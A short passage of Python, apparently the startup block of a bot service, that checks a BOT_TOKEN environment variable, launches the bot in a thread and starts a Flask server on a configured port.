    logger.info(f"\n📌 PORT: {PORT}")
    logger.info(f"📌 BOT_TOKEN: {'✅ SET' if BOT_TOKEN else '❌ NOT SET'}\n")

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN environment variable is not set!")
        sys.exit(1)

    bot_thread = Thread(target=run_bot_in_thread, daemon=False)
    bot_thread.start()

    time.sleep(5)

    logger.info(f"🚀 Starting Flask server on port {PORT}\n")

    try:
        app_flask.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False, threaded=True)
    except KeyboardInterrupt:
        logger.info("🛑 Keyboard interrupt")
        sys.exit(0)
